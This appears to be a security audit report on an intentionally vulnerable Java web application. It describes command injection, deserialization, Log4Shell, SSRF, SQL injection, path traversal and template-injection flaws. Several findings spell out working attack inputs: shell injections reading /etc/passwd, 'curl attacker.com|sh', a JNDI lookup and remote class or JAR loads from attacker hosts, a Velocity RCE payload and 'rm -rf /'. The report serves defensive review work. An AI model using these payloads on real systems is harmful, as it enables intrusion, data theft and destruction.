
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI registry exposed on all network interfaces
- **File**: `src/main/java/org/joychou/RMI/Server.java:20-22`
- **CWE**: CWE-306
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI registry is created on the default port 1099 with no authentication and no network interface restriction, so `createRegistry(1099)` binds to `0.0.0.0`. Any host that can reach the server can connect to the registry and invoke the exported remote object without any credentials. Beyond unauthorized invocation of remote methods, an unauthenticated RMI registry is a well-known attack surface: the registry endpoint deserializes data supplied by clients, so an attacker who can reach port 1099 can attempt Java deserialization attacks (e.g., gadget-chain payloads as used by ysoserial's RMI registry exploit) against the server's JVM, potentially achieving remote code execution depending on the JDK version and the classes on the server classpath. The service should be restricted to a trusted interface, protected by network-level access control, and run on a JDK with adequate serialization filtering (`jdk.serialFilter` / JEP 290) if RMI must be used at all.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` request parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:25-31`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The user-supplied `filepath` parameter is concatenated directly into a command string that is passed to `sh -c`. Because the command is executed through a shell, shell metacharacters are interpreted. An attacker can send `GET /codeinject?filepath=/tmp;cat /etc/passwd` (or `& whoami`, `` `id` ``, `$(...)`, etc.) to execute arbitrary operating-system commands on the server with the privileges of the application process. The command output is even returned in the HTTP response, giving the attacker direct feedback for full RCE and data exfiltration.

### [CRITICAL] OS Command Injection via `Host` request header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:40-48`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
builder.redirectErrorStream(true);
Process process = builder.start();
return WebUtils.convertStreamToString(process.getInputStream());
```
- **Explanation**: The `Host` HTTP header is fully attacker-controlled and is concatenated into a shell command executed via `sh -c`. An attacker sends a request such as:
  ```
  GET /codeinject/host HTTP/1.1
  Host: hacked by joychou;cat /etc/passwd
  ```
  The shell then executes `curl hacked by joychou;cat /etc/passwd`, running arbitrary commands. This results in unauthenticated remote code execution, with command output reflected back in the response.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: attacker-controlled `Origin` header reflected with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28-29`
- **CWE**: CWE-942 (Permissive Cross-domain Policies with Untrusted Domains) / CWE-346
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint copies the attacker-supplied `Origin` request header verbatim into the `Access-Control-Allow-Origin` response header and additionally sets `Access-Control-Allow-Credentials: true`. An attacker can host a page on any domain (e.g. `https://evil.com`) that performs a cross-origin `fetch(..., {credentials: 'include'})` against this endpoint using the victim's browser. Because the server echoes `https://evil.com` as the allowed origin and permits credentials, the browser will attach the victim's cookies/session and expose the response (including `LoginUtils`-style authenticated payloads used elsewhere in this controller, e.g. line 115) to the attacker's JavaScript, enabling cross-origin theft of authenticated user data.

### [MEDIUM] Overly broad origin whitelist: bare-domain `@CrossOrigin` combined with custom first-level/subdomain matching
- **File**: `src/main/java/org/joychou/controller/Cors.java:53`
- **CWE**: CWE-942 (Permissive Cross-domain Policies with Untrusted Domains)
- **Evidence**:
```java
/**
 * 重写Cors的checkOrigin校验方法
 * 支持自定义checkOrigin，让其额外支持一级域名
 * 代码：org/joychou/security/CustomCorsProcessor
 */
@CrossOrigin(origins = {"joychou.org", "http://test.joychou.me"})
@GetMapping("/sec/crossOrigin")
public String secCrossOrigin() {
```
- **Explanation**: The whitelist entry `joychou.org` is a bare registrable domain, and the accompanying custom `CustomCorsProcessor` explicitly extends origin checking to "support first-level domains", i.e. any subdomain of the whitelisted domain is accepted as a valid origin. Any attacker-controlled or hijackable subdomain of `joychou.org` (e.g. via subdomain takeover of a dangling DNS record, or a compromised developer-hosted subdomain such as `staging.joychou.org`) can then make credentialed cross-origin requests to this endpoint and read the response, since the CORS check passes for the whole `*.joychou.org` space. Whitelists should enumerate exact, scheme-qualified origins rather than trusting an entire domain suffix.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe deserialization of attacker-controlled cookie leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The value of the `rememberMe` cookie is fully attacker-controlled (cookies are set by the client, not the server). It is Base64-decoded and passed directly to a native `ObjectInputStream.readObject()` with no class filtering. If vulnerable gadget libraries are on the classpath (e.g., Commons-Collections, as noted in the comment referencing a ysoserial CommonsCollections5 payload), an attacker sends a crafted serialized payload in the cookie and achieves unauthenticated remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via `enableDefaultTyping` leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:90-93`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `payload` request parameter is deserialized with `enableDefaultTyping()`, which allows JSON to specify arbitrary classes to instantiate (`["com.x.Y", {...}]`). This is the well-known Jackson polymorphic typing deserialization flaw (CVE-2017-7525 family): an attacker supplies a gadget class reachable from the application classpath (e.g., JNDI-based gadgets such as `org.jsecurity.realm.jndi.JndiRealmFactory`, as hinted in the comment on line 87) and achieves remote code execution. The endpoint is unauthenticated and the parameter is directly attacker-supplied.

### [MEDIUM] Deserialization protection relies solely on a class blacklist and catches only `InvalidClassException`
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-82`
- **CWE**: CWE-694
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
in.close();
} catch (InvalidClassException e) {
```
- **Explanation**: The "secure" endpoint mitigates deserialization attacks only by blacklisting known gadget classes in `AntObjectInputStream`. Blacklists are bypassable: any gadget chain not on the list (new gadgets, other libraries present on the classpath, or gadgets added after the list was written) still results in code execution during `readObject()`. Additionally, only `InvalidClassException` is caught; other exceptions thrown by malicious classes during deserialization are not handled, and the fundamental pattern of deserializing untrusted user input remains. Deny-list filtering of untrusted deserialization is not a reliable defense (CWE-694: improper control of object identity / reliance on incomplete blacklist). A whitelist (allow-list) approach or eliminating native deserialization of user input is required.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization of user-controlled input leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    ...
    JSONObject ob = JSON.parseObject(params);
    return ob.get("name").toString();
```
- **Explanation**: The `/fastjson/deserialize` endpoint passes raw, attacker-controlled POST body directly to `JSON.parseObject()` with no `autoType` restriction, safe-mode enablement, or type whitelist. On vulnerable Fastjson versions (<= 1.2.24, and bypassable ranges up to 1.2.68 depending on configuration), an attacker can supply a JSON payload with an `@type` key that triggers instantiation of arbitrary classes and getter/setter invocation, achieving Remote Code Execution. The file itself contains a working proof-of-concept gadget at lines 32–33 (`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` with a malicious `_bytecodes` bytecode blob that executes `Runtime.exec`), confirming the intended attack path — the same class of payload can be POSTed to the live endpoint. Impact is full server compromise (arbitrary command execution under the application's privileges).

### [MEDIUM] Embedded working RCE exploit gadget (TemplatesImpl payload) shipped in source
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:32-33`
- **CWE**: CWE-489
- **Evidence**:
```java
String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", \"_bytecodes\": [\"yv66vgAAADEAOAo...\"], ...}";
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: A fully weaponized deserialization exploit (base64-encoded malicious bytecode whose static initializer invokes `Runtime.getRuntime().exec("open -a Calculator")`) is embedded in production source code. This provides attackers, insiders, or anyone with repository access with a ready-made RCE gadget targeting the vulnerable `JSON.parseObject` sink in the same codebase, and it will be compiled and shipped with the artifact. It should be removed from deployable code.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path traversal via `getOriginalFilename()` allows arbitrary file write
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `MultipartFile.getOriginalFilename()` is fully attacker-controlled and is concatenated directly to the fixed `/tmp/` prefix without any sanitization or `getCanonicalPath()` containment check. An attacker submits a multipart request with filename `../../etc/cron.d/pwn` (or `..%2f..%2fetc%2fcrond.d%2fpwn` depending on the client) and arbitrary bytes as the body. `Paths.get("/tmp/" + "../../etc/cron.d/pwn")` resolves outside the upload directory, so `Files.write` overwrites or creates any file writable by the application user. Impact includes overwriting application configuration, injecting crontab entries, overwriting JSP/template files for code execution, or corrupting system files — effectively remote code execution on the host.

### [CRITICAL] Path traversal in picture upload bypasses all three validation checks
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `/file/upload/picture` endpoint validates the file suffix, MIME type, and image content, but the final write destination is still derived from the unsanitized `getOriginalFilename()`. A filename such as `../../home/app/webapps/ROOT/shell.jpg` passes the suffix whitelist (`.jpg`), passes the MIME blacklist (attacker simply declares `image/jpeg`), and can be a valid JPEG containing embedded malicious content (e.g., HTML/JS polyglot or server-side template payload). The file is written to any attacker-chosen location. Additionally, the traversal path is also passed to `deleteFile(filePath)` (lines 107, 125, 136, 148), so a failed check with a traversal filename (`../../tmp/target`) lets an attacker delete arbitrary files on the filesystem (CWE-22 / arbitrary file deletion), e.g. destroying application or configuration files to cause denial of service or trigger recovery behavior.

### [MEDIUM] Race condition on shared static `randomFilePath` causes deletion of arbitrary/other users' temp files
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362 (Race Condition / Concurrent Execution Using Shared Resource)
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a mutable static field shared across all concurrent requests. Two simultaneous uploads overwrite each other's value, so `deleteFile(randomFilePath)` (lines 132 and the cleanup paths) may delete another request's temp file, or — combined with the path traversal above — a crafted filename can leave the field pointing at a path outside `/tmp` that a subsequent request deletes. This is a concrete concurrency flaw in security-relevant cleanup logic, not merely a code-quality issue, and it can be used to disrupt or delete files the attacker does not own.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] JWT cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The cookie stores the JWT authentication token but `cookie.setHttpOnly(true)` is never set, so the cookie is readable by client-side JavaScript. If any XSS vulnerability exists elsewhere in the application (or in a same-origin dependency), an attacker can steal the JWT via `document.cookie` and replay it to impersonate the user for up to 1 day (the token's cookie lifetime). The `Secure` flag is correctly set, but `HttpOnly` (and ideally `SameSite`) is missing. Note: the JWT itself is generated by `JwtUtils.generateTokenByJavaJwt` and parsed by `JwtUtils.getNicknameByJavaJwt`, which are not shown here, so no claims can be made about signature verification or algorithm confusion in this file.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – Remote Code Execution via JNDI lookup injection (Log4j2)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement) / CWE-506
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The unauthenticated HTTP endpoint `/log4j` passes the attacker-controlled request parameter `token` directly into `logger.error()`. On a vulnerable Log4j2 version (< 2.15.0, e.g. 2.14.1), the message is interpolated and the `${jndi:ldap://...}` lookup is resolved, causing the server to make an outbound LDAP/RMI connection to an attacker-controlled server and load a remote class, resulting in pre-authentication remote code execution (CVE-2021-44228). An attacker simply sends:

  `GET /log4j?token=${jndi:ldap://attacker.com:1389/Exploit}`

  The in-code comment ("Fix: Update log4j to lastet version") confirms the application ships a vulnerable Log4j2 version and that the default log level must be at least `error` (which `logger.error` guarantees) for the lookup to be evaluated. Impact is full server compromise. Remediation: upgrade to Log4j 2.17.1+ (or remove the `log4j-core` JNDI lookup capability via `log4j2.formatMsgNoLookups=true`), and never log raw user input.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal leading to arbitrary file read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}

private String getImgBase64(String imgFile) throws IOException {
    ...
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    }
```
- **Explanation**: The `filepath` request parameter is passed directly to `new File(imgFile)` / `Files.readAllBytes()` with no validation or canonicalization. An attacker can supply an absolute path (e.g. `/path_traversal/vul?filepath=/etc/passwd`) or a relative traversal sequence such as `../../../../../etc/passwd` (as noted in the endpoint's own comment) to read any file readable by the application user. The file contents are returned Base64-encoded in the HTTP response, giving a trivially exploitable arbitrary file read that can leak application configuration, hardcoded credentials, private keys, or source code. Note that the "secured" variant at `/path_traversal/sec` relies on `SecurityUtil.pathFilter()`, whose implementation is not shown here, so only the `/vul` endpoint can be confirmed as exploitable from the code provided.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via user-controlled QLExpress expression evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint takes the raw request body and passes it directly to `ExpressRunner.execute()` with no sandboxing (`QLExpressRunStrategy` is not configured). QLExpress expressions can instantiate arbitrary classes and invoke arbitrary methods, so an attacker can achieve full remote code execution by loading a remote class, exactly as documented in the comment above the handler:
```
url = 'http://attacker:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Hello').newInstance();
```
This gives the attacker arbitrary code execution on the server (the loaded class's constructor runs attacker-controlled bytecode).

### [HIGH] Incomplete expression sandbox relies on a blacklist, allowing sandbox bypass and RCE
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36-40`
- **CWE**: CWE-184 (Incomplete List of Disallowed Inputs) / CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
ExpressRunner runner = new ExpressRunner();
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/sec` endpoint still executes fully attacker-controlled expressions; the only protection is `QLExpressRunStrategy`, which is a **blacklist** of known-dangerous methods (e.g. `Runtime.exec`, `ProcessBuilder.start`). `addSecureMethod` appends to that blacklist — it does not restrict execution to `String#length()` as the comment claims. Any dangerous capability not on the blacklist remains reachable, e.g. remote class loading via `new java.net.URLClassLoader([new java.net.URL('http://attacker/')]).loadClass('Evil').newInstance()` (method invocation, not blacklisted), or side-effecting constructors such as `new java.io.FileWriter(...)`. Additionally, `setForbidInvokeSecurityRiskMethods`/`addSecureMethod` mutate **global static** state, so this per-request configuration affects all QLExpress runners in the JVM and is race-prone under concurrent requests. An attacker posting a crafted expression body to `/sec` achieves remote code execution despite the "secured" configuration.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The user-supplied request parameter `cmd` is passed directly to `Runtime.exec()` with no validation or sanitization. An attacker sends `GET /rce/runtime/exec?cmd=id` (or any arbitrary command, e.g. `cmd=cat /etc/passwd`) and the command is executed on the server with the application's privileges. The command output is returned in the HTTP response, giving the attacker full remote code execution and information disclosure.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68-70`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: Although the command is split into an array (which normally prevents shell metacharacter injection), the user-controlled `cmd` is passed as the argument to `sh -c`, so any shell syntax is interpreted. A request such as `GET /rce/ProcessBuilder?cmd=whoami` or `cmd=curl attacker.com|sh` executes arbitrary shell commands on the host, resulting in full remote code execution.

### [CRITICAL] Remote Code Execution via JavaScript Engine Loading Remote Script
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: Nashorn's `load()` fetches and executes a script from an attacker-controlled URL. By sending `GET /rce/jscmd?jsurl=http://attacker.com/evil.js` with a script such as `var a = mainOutput(); function mainOutput() { var x = java.lang.Runtime.getRuntime().exec("..."); }`, the attacker executes arbitrary Java code on the server (Nashorn exposes the full Java classpath). The `jsurl` value is also trivially injectable into the generated JS string (e.g. closing the quote), so no escaping mitigates this. Impact: unauthenticated remote code execution.

### [CRITICAL] Unsafe YAML Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows arbitrary Java object instantiation via global tags. An attacker sends `GET /rce/vuln/yarm?content=!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]`, causing the server to load an attacker-hosted JAR and execute its constructor code — full unauthenticated RCE. Note the sibling endpoint `/rce/sec/yarm` (line 118) correctly uses `SafeConstructor` and is not vulnerable.

### [CRITICAL] Arbitrary Groovy Code Execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The user-supplied `content` parameter is evaluated directly by `GroovyShell`, which executes arbitrary Groovy/Java code with full access to the JVM and OS. A request such as `GET /rce/groovy?content="id".execute().text` runs an operating system command; `"rm -rf /".execute()` or file reads/writes are equally possible. This is unauthenticated remote code execution.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:64-67`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with a raw `Statement`. An attacker can inject arbitrary SQL (e.g., `?username=' OR '1'='1` to dump all users, or `'; DROP TABLE users; --` depending on driver multi-statement settings). Since the query results (usernames and passwords) are returned in the HTTP response, this is directly exploitable for full data exfiltration via UNION-based or boolean-based injection.

### [CRITICAL] SQL Injection despite use of PreparedStatement (no placeholder)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-153`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
...
ResultSet rs = st.executeQuery();
```
- **Explanation**: `PreparedStatement` only prevents injection when parameters are bound via `?` placeholders. Here the user-controlled `username` is concatenated into the SQL string before `prepareStatement`, so the query is fully attacker-controlled. Exploitation is identical to the plain `Statement` case (e.g., `?username=joychou' or 'a'='a`), leading to authentication bypass or data exfiltration.

### [HIGH] SQL Injection via MyBatis `${}` interpolation (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:181-184`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The mapper method `findByUserNameVuln01` interpolates the parameter with MyBatis `${...}` (as documented in the Javadoc: `select * from users where username = 'joychou' or '1'='1'`), bypassing parameterization. An attacker controls the SQL context and can inject `OR` conditions, `UNION SELECT`, or stacked expressions to dump the `users` table (including password hashes), since results are returned directly to the client.

### [HIGH] SQL Injection via MyBatis `${}` in LIKE clause (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:191-194`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Per the Javadoc, the generated SQL is `select * from users where username like '%joychou' or '1'='1%'` — the parameter is string-substituted (`${}`) rather than bound. An attacker can break out of the LIKE literal and append arbitrary SQL conditions or UNION queries to extract all rows from the database.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:201-204`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated unsafely into the `ORDER BY` clause (per the Javadoc: `select * from users order by id desc-- asc`). Since ORDER BY cannot be parameterized, MyBatis `${}` is used and any SQL is accepted. An attacker can exploit this with time-based or error-based blind injection (e.g., `?sort=(select sleep(5))`) or `CASE WHEN` boolean injection to extract data, or inject subqueries into the ORDER BY expression.

### [MEDIUM] Sensitive data (plaintext passwords) written to logs and returned in HTTP responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:71-74` (also 114-118, 156-160)
- **CWE**: CWE-532
- **Evidence**:
```java
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
logger.info(info);
```
- **Explanation**: Passwords retrieved from the `users` table are logged at INFO level and returned verbatim in the HTTP response body of the `/sqli/jdbc/*` endpoints. Any user able to reach these endpoints obtains other users' credentials, and log files/aggregation systems retain plaintext passwords, amplifying the impact of any SQL injection or unauthorized access to these routes.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Full-featured SSRF with arbitrary file read via `URLConnection` (supports `file://` protocol)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The attacker-controlled `url` parameter is passed directly to `HttpUtils.URLConnection()` with no protocol or host validation. As documented in the code comment, `URLConnection` follows redirects and supports the `file`, `ftp`, `jar`, `netdoc` protocols. An attacker requests `/ssrf/urlConnection/vuln?url=file:///etc/passwd` to read arbitrary local files, or `http://127.0.0.1:...` / internal IPs to scan and access internal services (cloud metadata endpoints such as `http://169.254.169.254` included). The response body is returned to the attacker, making it a fully readable SSRF.

### [HIGH] SSRF via `HttpURLConnection` with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The raw user-supplied `url` is fetched server-side with redirects enabled by default. An attacker can probe the internal network, access internal-only services, and hit cloud instance metadata endpoints; the response body is returned to the attacker, enabling data exfiltration from the internal network.

### [HIGH] SSRF and arbitrary local file read via `URL.openStream()`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-134`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
int length;
byte[] bytes = new byte[1024];
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
while ((length = inputStream.read(bytes)) > 0) {
    outputStream.write(bytes, 0, length);
}
```
- **Explanation**: `new URL(url).openStream()` accepts any protocol the JDK URL handler supports, including `file://`, with no validation of the user-supplied `url`. `?url=file:///etc/passwd` streams the contents of arbitrary local files back in the HTTP response; `http://169.254.169.254/...` exposes cloud credentials. The file contents are written directly to the response output stream, giving the attacker full read access.

### [HIGH] SSRF via Apache HttpAsyncClient with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The user-controlled `url` is fetched by the server with no scheme/host checks and redirects followed by default. An attacker can reach internal-only services and read the returned response, enabling internal network scanning and exfiltration of internal service responses (e.g., cloud metadata credentials).

### [HIGH] SSRF via `RestTemplate` endpoints with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: `RequestHttp` fetches the attacker-controlled `url` server-side with redirects followed, returning the body to the attacker. This allows internal network access and cloud metadata exploitation. The sibling endpoint `/ssrf/restTemplate/vuln1` (lines 277-282) blocks redirects but still performs unvalidated server-side requests, so it is equally exploitable for internal SSRF.

### [HIGH] SSRF via Hutool `HttpUtil.get` with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The raw `url` request parameter is passed to `HttpUtil.get()`. An attacker supplies internal hostnames/loopback addresses or `file://`-style URLs supported by Hutool to read internal resources; the response is returned directly, allowing full exfiltration.

### [HIGH] DNS rebinding bypass of SSRF check (TOCTOU between check and request)
- **File`: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918 (also CWE-367 time-of-check/time-of-use)
- **Evidence**:
```
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The URL is validated by DNS resolution in `checkSSRFWithoutRedirect`, then `HttpUtil.get(url)` performs a *second, independent* DNS resolution. Because the code explicitly sets the DNS cache TTL to 0, an attacker controlling a DNS server can make the first resolution return a public IP (passing the check) and the second resolution return `127.0.0.1` or an internal IP (rebinding). The subsequent request then hits internal services and the response body is returned to the attacker, defeating the check entirely.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine) / CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The unauthenticated HTTP GET endpoint `/ssti/velocity` binds the `template` query parameter directly from user input and passes it as the template source to `Velocity.evaluate()`. Velocity templates support full expression evaluation, including reflection. An attacker can send a payload such as `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("whoami")` to execute arbitrary operating-system commands on the server, resulting in unauthenticated remote code execution, full server compromise, and potential lateral movement. No authentication, authorization, or input validation is applied before evaluation.

